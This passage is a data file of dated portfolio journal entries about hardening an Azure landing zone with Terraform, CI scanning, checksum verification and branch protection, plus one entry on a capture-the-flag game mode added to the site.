    id: 'secure-azure-landing-zone-entry-18-keyvault-endpoint-plan-matched',
    date: '2026-09-30',
    category: 'Secure Azure Landing Zone',
    title: 'The Key Vault endpoint, and a plan that finally matched',
    workedOn: [
      "Added the second private endpoint, for the Key Vault: the same pattern as blob with three different values, the vault's ID, the sub-resource vault, and the vault's DNS zone",
      'Read the plan line by line rather than trusting the green check, since a wrong sub-resource name or the blob zone pasted into the zone group would both pass validate without complaint',
      'Got exactly 1 to add, 0 to change, 0 to destroy, and the diagnostic settings refreshed with no diff, confirming the metric fix held on a new PR',
      'Checked right after merging and saw only the blob endpoint, since main was still waiting on approval and nothing reaches Azure until Apply runs',
      "After approving, confirmed both endpoints as Approved, with the vault's A record at 10.0.2.5, the next free address after blob's 10.0.2.4",
    ],
    body: [
      "I added the second private endpoint, for the Key Vault. It is the same pattern as blob with three different values: the vault's ID, the sub-resource vault, and the vault's DNS zone. Two slips would have passed validate without complaint: a wrong sub-resource name, or the blob zone pasted into the zone group. So I read the plan line by line instead of trusting the green check. It said exactly 1 to add, 0 to change, 0 to destroy. The diagnostic settings refreshed with no diff, so the metric fix held on a new PR.",
      "My first check after merging showed only the blob endpoint. The merge had worked, but the main run was still waiting for my approval, and nothing reaches Azure until the Apply runs. After approving, both endpoints showed Approved. The vault's A record came up at 10.0.2.5, the next free address after blob's 10.0.2.4, since Azure reserves the first four in every subnet.",
      'From my laptop, nslookup for the vault goes through privatelink.vaultcore.azure.net and ends at a public address, the same as blob. That is what should happen outside the VNet. Inside it, both names now resolve to private IPs.',
      'A merged PR only changes code. Check that the change has reached Azure before checking whether it works.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ22.webp'],
    tools: ['Terraform', 'Azure', 'Azure DevOps'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'private endpoints',
      'private DNS',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-17-diagnostic-diff-blocked-push',
    date: '2026-09-29',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title:
      'Fixing a diff that kept coming back, and a push that did not get through',
    workedOn: [
      'Fixed the recurring diagnostic settings diff by declaring the disabled metric categories in code: AllMetrics on the vault, Capacity and Transaction on blob storage, all with enabled = false',
      'Expected the next plan to show 2 changes putting back what the last apply had removed. It said No changes instead, since Azure had never actually removed them, it just kept reporting categories whatever code sent',
      'Branched from origin/main and had Git set main as its upstream by default, so a VS Code push went straight to main',
      'Watched the branch ruleset reject the push twice with "Changes must be made through a pull request", the first time it blocked a real mistake rather than a test',
      'Pushed the branch under its own name and merged through a PR instead',
    ],
    body: [
      'The diagnostic settings from the audit logging work had been showing up as changes on every plan. When you create a diagnostic setting, Azure records every metric category the resource supports, each one switched off. My code did not mention them, so every plan tried to remove them, and Azure kept reporting them anyway. The fix was to declare them in code: AllMetrics on the vault, and Capacity and Transaction on blob storage, all with enabled = false.',
      'I expected the next plan to show 2 changes, putting back entries the last apply had removed. It said No changes, and the apply after merging did nothing. The earlier apply had never removed them in the first place, because Azure keeps them whatever you send. That is why the diff kept coming back. My prediction was wrong, and the result proved the fix better than the prediction would have.',
      'Getting it merged went wrong first. I made the branch from origin/main, and Git set main as its upstream without telling me. When VS Code pushed my commit, it pushed to main. The ruleset I set up earlier rejected it twice with "Changes must be made through a pull request". That was the first time it blocked a real mistake rather than a test. I pushed the branch under its own name and went through a PR.',
      'A control you have only tested on purpose has not been proven yet. The first time it catches a real mistake is when you find out it works.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ21.webp'],
    tools: ['Terraform', 'Azure', 'Git', 'GitHub'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'branch protection',
      'Log Analytics',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-16-approve-known-diff-verify-endpoint',
    date: '2026-09-29',
    category: 'Secure Azure Landing Zone',
    title:
      'Approving a plan I knew was not clean, and checking the endpoint worked',
    workedOn: [
      'Merged the blob private endpoint with the diagnostic settings diff still in it, approving 7 to add, 2 to change, 0 to destroy on purpose, since the fix for the 2 was already planned for its own PR',
      'Checked the result after apply instead of trusting the green pipeline: the endpoint connection shows Approved, with an A record for the storage account at 10.0.2.4, the first usable address in the subnet',
      "Confirmed from my laptop that nslookup resolves through the privatelink name to the storage account's public IP, which the firewall still blocks, since my laptop is not in the VNet",
    ],
    body: [
      'I merged the blob private endpoint with the diagnostic settings diff still in it. At the approval gate, the plan matched the PR: 7 to add, 2 to change, 0 to destroy. The only ~ lines removed metric entries that were already switched off, and nothing touched the storage account or the Key Vault. I approved on purpose, knowing what the 2 changes were and that the fix would follow in its own PR.',
      'After the apply, I checked the result instead of trusting the green pipeline. The endpoint connection is Approved. The private DNS zone has an A record for the storage account at 10.0.2.4, the first usable address in the subnet, since Azure reserves the first four. Azure wrote that record itself, through the zone group.',
      "From my laptop, nslookup goes through the privatelink name and ends at the storage account's public IP, which the firewall still blocks. That is expected, because my laptop is not in the VNet. From inside it, the same lookup would stop at 10.0.2.4.",
      'Approving a plan that is not clean is fine if you can explain every line of it. Approving without reading it is not.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ20.webp'],
    tools: ['Terraform', 'Azure', 'Azure DevOps'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'private endpoints',
      'private DNS',
    ],
  },
  {
    id: 'ctf-map-entry-1-game-mode-and-hidden-flag',
    date: '2026-09-26',
    category: 'Portfolio Site',
    title:
      'A game mode for this site, with a real flag hidden in it (Just for fun)',
    workedOn: [
      'Added an optional 3D capture-the-flag map at /play: each page of the site is a flag, and you drive to one and press Enter to open it',
      'Kept the normal site as the default and put all the 3D code in its own chunk, so the main bundle only grew by about 1 KB',
      'Found the reflective floor showed nothing because the shader multiplies the reflection by the floor colour, and mine was almost black',
      'Self-hosted the fonts instead of loading them from Google Fonts, and added a Content Security Policy to the build',
      'Hid a real flag on the map',
      'Web browser only not available on phone',
    ],
    body: [
      'I added a game mode to this site. The Play CTF Map button on the home page opens a 3D arena styled on the grid from Tron. You drive a small program called the Bit around it, and each page of the site is a flag. Get close to one, press Enter, and you land on that page. The normal site stays the default, since nobody should have to play a game to read my CV.',
      'I built it with help from Claude Code over one Saturday, one phase at a time, committing each phase before starting the next.',
      'It uses Three.js through React Three Fiber, which comes to about 300 KB gzipped. All of it sits in its own chunk that only downloads when someone opens the map. The main bundle grew by about 1 KB.',
      'The reflective floor showed nothing at first. Reading the shader explained it: the reflection is multiplied by the floor colour, and my floor was almost black, so the result was almost black too. Raising the reflection strength from 3 to 50 fixed it.',
      "Two decisions came from this being a security portfolio. The fonts are bundled with the site instead of loaded from Google Fonts, so opening the map does not send a visitor's IP address to Google. The build also adds a Content Security Policy now. GitHub Pages cannot send response headers, so the policy goes in a meta tag, with the one inline script allowed by its hash. Browsers ignore frame-ancestors in a meta tag, so there is still no clickjacking protection on this host.",
      'While I was in there, moving the Tailwind build plugin into devDependencies and running npm audit fix took the audit to 0 findings.',
      'There is also a real flag hidden on the map, in the usual flag{...} format. The boot screen tells you where to start looking. The string is base64 encoded in the bundle, so searching the source for flag{ finds nothing, but decoding it counts as a solve too.',
      'A static site cannot keep a secret. Anyone can read the bundle, so the flag is a game string and nothing real goes near it.',
    ],
    screenshots: ['CTFMap/CTFMap1.webp'],
    tools: ['React Three Fiber', 'Three.js', 'Vite', 'Claude Code'],
    tags: [
      'CTF Map',
      'Three.js',
      'Content Security Policy',
      'self-hosted fonts',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-15-private-endpoint-plan-drift',
    date: '2026-09-26',
    category: 'Secure Azure Landing Zone',
    title: 'A private endpoint, and a plan with two changes I had not made',
    workedOn: [
      'Added the blob private endpoint in the new subnet and pointed it at the private DNS zone, so Azure writes the A record itself',
      'Expected a PR plan of 7 to add and nothing else, and got 7 to add, 2 to change',
      'Traced the 2 changes to the diagnostic settings from the audit logging work: Azure records every metric category on a setting, switched off, and my code does not mention them, so Terraform planned to remove them',
      'Have not merged yet: the fix is to declare the disabled metric blocks in code and check the plan drops to 0 to change',
    ],
    body: [
      'I added the blob private endpoint in the new subnet and pointed it at the private DNS zone, so Azure writes the A record itself. I expected a PR plan of 7 to add and nothing else. It showed 7 to add, 2 to change.',
      'The storage account was not in the changes. They were the two diagnostic settings from the audit logging work. Azure records every metric category on a diagnostic setting, switched off. My code does not mention them, so Terraform planned to remove them. Applying it would do no harm, but Azure keeps reporting those entries, so the change would come back on every plan.',
      'I have not merged. The fix is to declare the disabled metric blocks in code, then check the plan drops to 0 to change. That is next time.',
      'A harmless change that shows up on every plan still costs something, because it trains you to skim past the ~ lines.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ19.webp'],
    tools: ['Terraform', 'Azure', 'Azure DevOps'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'private endpoints',
      'Log Analytics',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-14-private-dns-zones',
    date: '2026-09-26',
    category: 'Secure Azure Landing Zone',
    title: 'Private DNS zones, and a plan that counted more than I had written',
    workedOn: [
      'Added two private DNS zones, privatelink.blob.core.windows.net and privatelink.vaultcore.azure.net, and linked each one to the VNet',
      'Learned the zone names are fixed by Azure for each service, and the redirect only works with the exact one',
      "Found the PR plan said 6 to add when this step only wrote 4 resources: step 1's subnet is committed on the branch but not merged, and Apply only runs on main, so every PR plan counts everything Azure does not have yet",
    ],
    body: [
      'The second step of the private endpoints work was DNS. I added two private DNS zones and linked each one to the VNet. I could not pick the names, since Azure fixes a zone name for each service.',
      'The redirect works like this. Public DNS already answers salzstcg314215.blob.core.windows.net with a CNAME to the same name under privatelink. Any VNet linked to my zone can answer that second name with a private IP. A zone that is not linked to the VNet does nothing, which makes the link the easiest piece to leave out.',
      "The PR plan said 6 to add, but this step only wrote 4 resources. Step 1's subnet is committed on the branch but has not been merged, and Apply only runs on main. So every PR plan counts everything on the branch that Azure does not have yet. The 2 extra resources came from step 1.",
      'A plan compares your code with what is actually deployed, not with your last commit. Before calling a count wrong, check where the counting starts.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ18.webp'],
    tools: ['Terraform', 'Azure', 'Azure DevOps'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'private endpoints',
      'private DNS',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-13-private-endpoint-subnet',
    date: '2026-09-26',
    category: 'Secure Azure Landing Zone',
    title:
      'A subnet for private endpoints, and an NSG that does not do much yet',
    workedOn: [
      'Started the private endpoints work with the network they will sit in: a new subnet, salz-pe-subnet on 10.0.2.0/24, with the existing NSG associated',
      'Kept the endpoints out of the workload subnet, so access to them can be managed on its own later',
      'Found that the NSG association is mostly not a control yet: private endpoint network policies are off by default on a new subnet, and while they are off, NSG rules do not apply to endpoint traffic',
      "Checked the PR's plan before merging: 2 to add, 0 to change, 0 to destroy",
    ],
    body: [
      'I started the private endpoints work with the network they will sit in: a new subnet, salz-pe-subnet on 10.0.2.0/24, with the existing NSG associated. The endpoints could have gone in the workload subnet. A separate subnet keeps them apart from workloads, so access to them can be managed on its own later.',
      'The NSG association looks like a security control but mostly is not one yet. On a new subnet, private endpoint network policies are off by default, and while they are off, NSG rules do not apply to endpoint traffic. The association is there so the subnet matches the other one, not because it filters anything.',
      "Before merging I checked the PR's plan: 2 to add, 0 to change, 0 to destroy. After the storage account replace earlier in the project, I read the counts before approving, not after.",
      'A control being attached does not mean it is enforced. Check what actually applies it before counting it as protection.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ17.webp'],
    tools: ['Terraform', 'Azure', 'Azure DevOps'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'private endpoints',
      'network security',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-12-diagnostic-logging-azu-0057',
    date: '2026-09-25',
    category: 'Secure Azure Landing Zone',
    title: 'Adding diagnostic logging, and testing a suppression honestly',
    workedOn: [
      'Added a Log Analytics workspace and two diagnostic settings: the Key Vault AuditEvent log, and the blob service read, write, and delete logs',
      'Learned the storage setting has to target /blobServices/default, not the account: a setting on the account only collects metrics, and nothing warns you',
      'Removed the AZU-0057 suppression on a PR commit to test whether the logging fixed the finding. Trivy still failed, because the rule only looks for the legacy Storage Analytics setting inside the storage account block',
      'Restored the suppression without the 31 Dec expiry, with a reason naming the resource that provides the logs',
    ],
    body: [
      "The logging was meant to fix the AZU-0057 finding I had accepted with a 31 Dec expiry. To check, I removed the suppression on a PR commit. An ignored finding does not appear in Trivy's counts, so that was the only honest test.",
      'Trivy still failed. The rule only looks for the legacy Storage Analytics setting inside the storage account block, and the new logging lives in a separate diagnostic setting.',
      'I restored the suppression without the expiry, with a reason that names the resource providing the logs. The expiry had meant "fail me if I forget to fix this". With logging in place, the gap is in the rule, and an expiry would fail a working pipeline.',
      'A passing or failing check tells you what the rule looks for, not whether you are secure. When they disagree, test it, then write down which one is right and why.',
    ],
    screenshots: ['SecureAzureLandingZone/SALZ16.webp'],
    tools: ['Terraform', 'Azure', 'Trivy', 'Log Analytics'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'logging',
      'Trivy',
      'CI/CD pipeline',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-11-terraform-install-template',
    date: '2026-09-25',
    category: 'Secure Azure Landing Zone',
    title: 'Verifying the Terraform binary with a shared install template',
    workedOn: [
      'Found the pipeline downloaded the Terraform binary without a checksum, even though the binary is what checks the provider lock-file hashes',
      'Found the install copied into three stages and already drifted: Validate used a version variable, Plan and Apply hardcoded the version in the URL',
      "Moved it into one ADO step template, templates/install-terraform.yml, which downloads Terraform 1.9.8 with HashiCorp's SHA256SUMS file and verifies it under set -euo pipefail",
      'Restructured Plan and Apply, since their install ran inside the AzureCLI@2 script: cd ../terraform became cd terraform',
      'Caught a missing template line in the Plan stage on my first attempt',
    ],
    body: [
      "The Terraform binary checks the provider's lock-file hashes, and the pipeline was downloading it without a checksum. The tool at the bottom of the verification chain was the one piece nobody checked. The install was also copied into three stages and had already drifted.",
      "I moved it into one step template that verifies the download against HashiCorp's SHA256SUMS file. Each stage now pulls it in with a single - template: line. Plan and Apply needed a small restructure, because their install ran inside the AzureCLI@2 script.",
      'My first attempt missed the template line in the Plan stage. If the hosted image ships its own Terraform, Plan would have run green on an unverified, different version, the exact drift the template exists to prevent.',
      'When you deduplicate code, check every place that used the old copy. A missing include can fail silently, just like a wrong condition.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ14.webp',
      'SecureAzureLandingZone/SALZ15.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'supply chain security',
      'CI/CD pipeline',
      'Azure DevOps',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-10-pr-gate-branch-protection',
    date: '2026-09-24',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title: 'Gating main: PR trigger, skipped Apply, and a branch ruleset',
    workedOn: [
      'Added a pr: trigger so pull requests into main run Validate, Trivy, and Plan',
      "Added ne(variables['Build.Reason'], 'PullRequest') as a condition on the Apply stage, so a PR shows what would change without deploying it",
      "Turned off fork builds in ADO, since the repo is public and a stranger's PR would otherwise run their version of my pipeline YAML with my Azure credentials",
      'Added a GitHub ruleset on main: require a PR, require the Azure Pipelines check, block force pushes, and allow no bypass, including for me as admin',
      'Tested each control by triggering the case it should block: a direct push to main was rejected, and Apply showed as skipped on the PR',
    ],
    body: [
      'Until today, anyone with push access could commit straight to main and deploy, me included. Any control I had added (the lock file, readonly init, the Trivy checksum, the #trivy:ignore comments) could be removed with a single unreviewed commit.',
      "The fix has four parts: a pr: trigger, a condition that skips Apply on PRs, fork builds turned off, and a ruleset on main with no bypass. Fork builds mattered most because the repo is public, and a stranger's PR would run their pipeline YAML with my Azure credentials.",
      'The condition line took three attempts. The first had a typo in condition, a missing bracket, and Build Reason with a space instead of a dot. The first two would have failed loudly. The space would have failed silently: the variable lookup returns an empty string, the condition is always true, and Apply would have run on every PR while the YAML looked correct.',
      'A control that fails silently is worse than no control, because you stop looking. I test each one by triggering the case it is meant to block.',
    ],
    tools: ['Azure DevOps', 'GitHub', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'branch protection',
      'CI/CD pipeline',
      'supply chain security',
      'Azure DevOps',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-19-provider-lock-file',
    date: '2026-09-24',
    category: 'Secure Azure Landing Zone',
    title: 'Pinning the azurerm provider with the lock file',
    workedOn: [
      'Found that main.tf asks for azurerm ~> 3.0, a version range, and .terraform.lock.hcl was in .gitignore, so the pipeline resolved the range fresh on every run and trusted whatever the registry returned',
      "Removed the lock file from .gitignore and ran terraform providers lock -platform=linux_amd64 -platform=darwin_arm64, so it holds checksums for both my Mac and the pipeline's Linux agent",
      'Added -lockfile=readonly to all three terraform init calls, so init fails on a mismatch instead of rewriting the lock file',
    ],
    body: [
      "main.tf asks for azurerm ~> 3.0, which is a range. With the lock file in .gitignore, the pipeline resolved that range fresh on every run and trusted whatever the registry returned. That matters for azurerm, since the provider runs with the pipeline's Azure credentials.",
      "I un-ignored the lock file and generated checksums for both platforms, my Mac and the pipeline's Linux agent. With -lockfile=readonly on every init, a mismatch fails the run, and a provider upgrade only happens when I run terraform init -upgrade locally and commit the result.",
      'The lock file does for the provider what my SHA-256 check does for Trivy, and Terraform ships it for free. Ignoring it in .gitignore threw that protection away.',
    ],
    tools: ['Terraform', 'Azure DevOps'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'supply chain security',
      'CI/CD pipeline',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-9-tfsec-to-trivy',
    date: '2026-09-24',
    category: 'Secure Azure Landing Zone',
    title: 'Swapping tfsec for Trivy, and a replacement that half-failed',
    workedOn: [
      "Replaced tfsec, installed by piping a script from GitHub's master branch into bash with no version pin or checksum, with Trivy v0.74.0 downloaded from the GitHub release and verified against its SHA-256 checksum file before extracting",
      'Added set -euo pipefail after finding the checksum check did nothing: bash kept running after the failed check, so a tampered download would have printed FAILED and been installed anyway',
      'Pasted the storage account fixes onto the Key Vault by mistake. terraform validate flagged the unsupported settings, but not the misplaced #trivy:ignore comments',
      'Trivy found four storage account problems tfsec had passed. Fixed two (network_rules deny default, infrastructure encryption) and accepted two (GRS replication, Storage Analytics logging) with written #trivy:ignore reasons',
      'The infrastructure encryption change forced a replace that failed halfway: Azure rejected the new account with StorageAccountAlreadyTaken 6 seconds after Terraform deleted the old one. Renamed the empty account and deployed a fresh plan',
    ],
    body: [
      "The tfsec install piped a script from GitHub's master branch straight into bash, with no version pin and no checksum. tfsec's own logs also said it's being folded into Trivy. I replaced it with Trivy v0.74.0, downloaded directly from the GitHub release and checked against the release's SHA-256 checksum file before extracting.",
      'I made two mistakes along the way. The checksum check did nothing at first. Bash keeps running after a failed command unless you tell it otherwise, so a tampered download would have printed FAILED and then been installed and run anyway. set -euo pipefail at the top of the script turned the check into a real gate.',
      "I also pasted the fixes onto the Key Vault instead of the storage account. terraform validate caught the settings the Key Vault doesn't support. It would not have caught the misplaced #trivy:ignore comments, because they're valid syntax attached to the wrong resource.",
      "Trivy found four problems on the storage account that tfsec had passed. I fixed two: a network_rules deny default and infrastructure encryption. I accepted the other two with inline #trivy:ignore comments and written reasons. GRS replication is a durability and cost choice for an account holding no data. Storage Analytics logging would only cover queues, which I don't use, so the proper fix is diagnostic settings sent to Log Analytics later.",
      "Infrastructure encryption can't be enabled on an existing account, so the plan showed a replace (-/+). Terraform deleted the account, then tried to create the new one 6 seconds later. Azure rejected it with StorageAccountAlreadyTaken, because globally unique names take time to be released after a deletion. The account was empty, so I renamed it and deployed a fresh plan.",
      "A replace is a delete followed by a create, and it can fail between the two. On an account holding real data, I'd plan that change as a migration.",
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ23.webp',
      'SecureAzureLandingZone/SALZ24.webp',
      'SecureAzureLandingZone/SALZ25.webp',
    ],
    tools: ['Trivy', 'Terraform', 'Azure DevOps', 'Azure'],
    tags: [
      'Secure Azure Landing Zone',
      'Trivy',
      'supply chain security',
      'checksum verification',
      'Terraform',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-8-tfsec-fixes-first-apply',
    date: '2026-09-24',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title: 'Fixing the tfsec findings and the first real deployment',
    workedOn: [
      'Fixed the CRITICAL tfsec finding by adding a network_acls block with default_action = "Deny" and bypass = "AzureServices". Setting public_network_access_enabled = false did not satisfy the scanner; it wanted the deny rule written into the config',
      'Fixed the MEDIUM finding by setting soft_delete_retention_days = 7 alongside purge_protection_enabled',
      'Ran terraform fmt to fix a misindented network_acls block that would have failed the fmt -check stage before the scan ran',
      'First real Apply: Validate -> Security Scan -> Plan -> manual approval -> Apply ran green end to end, and salz-rg now exists in Azure with the VNet, subnet, deny-by-default NSG, storage account, and Key Vault',
    ],
    body: [
      'Yesterday the security scan flagged two problems with my Key Vault config. Today I fixed both and got the whole pipeline green for the first time.',
      'The CRITICAL finding needed a network_acls block with default_action = "Deny" and bypass = "AzureServices". The MEDIUM finding needed soft_delete_retention_days = 7, which keeps deleted secrets recoverable for a week before anyone can purge them. I indented the new block wrong, which would have failed fmt -check before the scan ran; terraform fmt fixed it.',
      'The first real Apply ran the full pipeline end to end, and salz-rg now exists in Azure. I wrote every resource in it, and none of it deployed until the scanner passed it.',
      'The Portal showed four resource groups where I expected two. Azure creates NetworkWatcherRG the first time a VNet appears in a region, and linking Azure DevOps to the subscription creates VisualStudioOnline-<id>. I left both alone. I also should not delete Terraform-managed resources by hand in the Portal, because Terraform state would stop matching what exists in Azure. terraform destroy is the tool for that.',
      'Yesterday the gate blocked a deployment. Today I fixed the Key Vault config until it passed, and left the check itself untouched.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ12.webp',
      'SecureAzureLandingZone/SALZ13.webp',
    ],
    tools: ['Terraform', 'Azure', 'Azure DevOps', 'tfsec'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'Key Vault',
      'tfsec',
      'CI/CD pipeline',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-7-main-tf-resource-by-resource',
    date: '2026-09-23',
    category: 'Secure Azure Landing Zone',
    title: 'Writing the actual Terraform: main.tf, resource by resource',
    workedOn: [
      "Wrote the landing zone's real infrastructure by hand, validating after each addition: resource group, VNet + subnet, NSG (deny-by-default, no explicit rules, relying on Azure's implicit deny-all), NSG-subnet association, storage account, Key Vault",
      'Learned the implicit dependency graph: writing azurerm_resource_group.main.name instead of a literal string tells Terraform the creation and destruction order, with no depends_on needed',
      'Learned data sources vs resources: data "azurerm_client_config" "current" {} reads who Terraform is authenticated as (used for tenant_id on the Key Vault) without creating anything',
      'Set security defaults myself instead of relying on the provider: TLS 1.2 minimum, HTTPS-only, and no public network access on the storage account; RBAC authorization and purge protection on Key Vault',
      "Learned that purge_protection_enabled can't be turned off for the life of the vault, so enabling it is a decision to make up front",
      'Left variables.tf for later (everything is hardcoded) and flagged it in the repo, a reasonable tradeoff for a proof of concept',
      'Fixed a housekeeping bug: terraform fmt -check flagged trailing whitespace and misaligned = signs from editing by hand. Running terraform fmt without -check cleared them',
      'Ran the pipeline against the new main.tf: tfsec flagged two findings on the Key Vault, a critical missing network ACL and a medium finding for soft_delete_retention_days not explicitly set',
    ],
    body: [
      "Wrote the landing zone's real infrastructure by hand, resource by resource, validating after each addition: resource group, then VNet and subnet, then an NSG (deny-by-default, no explicit rules, relying on Azure's implicit deny-all), the NSG-subnet association, a storage account, and a Key Vault.",
      'Two Terraform concepts clicked while I wrote this. The first was the implicit dependency graph: writing azurerm_resource_group.main.name instead of retyping a literal string tells Terraform the creation and destruction order, with no depends_on needed. The second was data sources versus resources. data "azurerm_client_config" "current" {} reads who Terraform is authenticated as (I used it to get tenant_id for the Key Vault) and creates nothing.',
      "I set security defaults myself instead of relying on the provider's: TLS 1.2 minimum, HTTPS-only, and no public network access on the storage account; RBAC authorization and purge protection on Key Vault. purge_protection_enabled can't be turned off for the life of the vault, so I had to decide on it up front.",
      "I left variables.tf for later, so everything is hardcoded for now. That's a reasonable tradeoff for a proof of concept, and I flagged it in the repo.",
      'terraform fmt -check also flagged trailing whitespace and misaligned = signs from editing by hand. Running terraform fmt without -check fixes them, and it is worth doing before each commit.',
      'Ran the pipeline against the new main.tf and tfsec came back with two findings on the Key Vault: a critical for the missing network ACL, and a medium for soft_delete_retention_days not being explicitly set.',
    ],
    codeSnippets: [
      {
        label: 'tfsec finding: azure-keyvault-specify-network-acl',
        code: `Result #1 CRITICAL Vault network ACL does not block access by default.
────────────────────────────────────────────────────────────────────────────────
  main.tf:57-66
────────────────────────────────────────────────────────────────────────────────
   57    resource "azurerm_key_vault" "main" {
   58      name                          = "salz-kv-cg314214"
   59      location                      = azurerm_resource_group.main.location
   60      resource_group_name           = azurerm_resource_group.main.name
   61      tenant_id                     = data.azurerm_client_config.current.tenant_id
   62      sku_name                      = "standard"
   63      purge_protection_enabled      = true
   64      enable_rbac_authorization     = true
   65      public_network_access_enabled = false
   66  }
────────────────────────────────────────────────────────────────────────────────
          ID azure-keyvault-specify-network-acl
      Impact Without a network ACL the key vault is freely accessible
  Resolution Set a network ACL for the key vault

  More Information
  - https://aquasecurity.github.io/tfsec/v1.28.14/checks/azure/keyvault/specify-network-acl/
  - https://registry.terraform.io/providers/hashicorp/azurerm/latest/docs/resources/key_vault#network_acls`,
      },
      {
        label: 'tfsec finding: azure-keyvault-no-purge',
        code: `Result #2 MEDIUM Resource should have soft_delete_retention_days set between 7 and 90 days in order to enable purge protection.
────────────────────────────────────────────────────────────────────────────────
  main.tf:57-66
────────────────────────────────────────────────────────────────────────────────
   57    resource "azurerm_key_vault" "main" {
   58      name                          = "salz-kv-cg314214"
   59      location                      = azurerm_resource_group.main.location
   60      resource_group_name           = azurerm_resource_group.main.name
   61      tenant_id                     = data.azurerm_client_config.current.tenant_id
   62      sku_name                      = "standard"
   63      purge_protection_enabled      = true
   64      enable_rbac_authorization     = true
   65      public_network_access_enabled = false
   66  }
────────────────────────────────────────────────────────────────────────────────
          ID azure-keyvault-no-purge
      Impact Keys could be purged from the vault without protection
  Resolution Enable purge protection for key vaults

  More Information
  - https://aquasecurity.github.io/tfsec/v1.28.14/checks/azure/keyvault/no-purge/
  - https://registry.terraform.io/providers/hashicorp/azurerm/latest/docs/resources/key_vault#purge_protection_enabled`,
      },
    ],
    links: [
      {
        label: 'tfsec check: Key Vault network ACL',
        url: 'https://aquasecurity.github.io/tfsec/v1.28.13/checks/azure/keyvault/specify-network-acl/',
      },
      {
        label: 'tfsec check: Key Vault purge protection',
        url: 'https://aquasecurity.github.io/tfsec/v1.28.13/checks/azure/keyvault/no-purge/',
      },
    ],
    tools: ['Terraform', 'Azure', 'tfsec'],
    tags: [
      'Secure Azure Landing Zone',
      'Terraform',
      'Key Vault',
      'infrastructure as code',
      'tfsec',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-6-apply-stage-deployment-jobs',
    date: '2026-09-23',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title:
      'Azure DevOps pipeline: Apply stage, deployment jobs and manual approval',
    workedOn: [
      'Built the final stage using a deployment: job targeting the production ADO Environment, with an approval check attached, rather than a bare job:',
      'The deployment: job makes ADO pause and wait for a human to approve before any real infrastructure changes, so the pipeline enforces segregation of duties on every run',
      "Hit two bugs from the same root misunderstanding: deployment jobs don't behave like regular job:s",
      "First: deployment jobs don't auto-checkout the source repo the way regular jobs do, so terraform apply had no .tf files or backend config until an explicit - checkout: self step was added",
      'Second: the downloaded plan artifact lands under $(Pipeline.Workspace)/<artifact-name>/, separate from the checked-out source, so apply had to run from the terraform/ source directory while pointing at the plan file by its full workspace path',
      'Pipeline is now end-to-end: Validate -> Security Scan -> Plan (published as artifact) -> manual approval gate -> Apply, applying the exact approved plan rather than re-planning',
    ],
    body: [
      'Built the final stage with a deployment: job targeting the production ADO Environment, with an approval check attached, instead of a bare job:. That makes ADO pause the pipeline and wait for a human to approve before any real infrastructure changes, so the pipeline enforces segregation of duties on every run.',
      "I hit two bugs from the same misunderstanding: deployment jobs behave differently from regular job:s. First, deployment jobs don't auto-checkout the source repo the way regular jobs do. Without a - checkout: self step, terraform apply had no .tf files or backend config to work with.",
      'Second, the downloaded plan artifact lands under $(Pipeline.Workspace)/<artifact-name>/, separate from the checked-out source. I had to run apply from the terraform/ source directory and point it at the plan file by its full workspace path.',
      "I had treated deployment: and job: as a naming difference. They come with different defaults, and I only found out when files I expected weren't there.",
      'The pipeline now runs end to end: Validate -> Security Scan -> Plan, published as an artifact -> a manual approval gate -> Apply, using the exact approved plan instead of re-planning. I debugged every stage out of a real failure before it passed.',
    ],
    screenshots: [
      'SecureAzureLandingZone/SALZ10.webp',
      'SecureAzureLandingZone/SALZ11.webp',
    ],
    tools: ['Azure DevOps', 'Terraform', 'YAML'],
    tags: [
      'Secure Azure Landing Zone',
      'Azure DevOps',
      'CI/CD pipeline',
      'Terraform',
      'deployment gate',
    ],
  },
  {
    id: 'secure-azure-landing-zone-entry-5-plan-stage-oidc-auth',
    date: '2026-09-23',
    category: 'Secure Azure Landing Zone',
    milestone: true,
    title:
      'Azure DevOps pipeline: Plan stage, bootstrap and OIDC auth debugging',
    workedOn: [
      'Built the Plan stage, the biggest stage yet and the first to touch real Azure',
      'Bootstrapped state infra: a standalone rg-tfstate resource group, storage account, and blob container to hold Terraform state, kept separate from the landing zone resources and created by hand with az cli instead of Terraform',
      'Set up an Azure Resource Manager service connection (azure-landing-zone-connection) using workload identity federation, so the pipeline authenticates with a short-lived federated token instead of a stored secret',
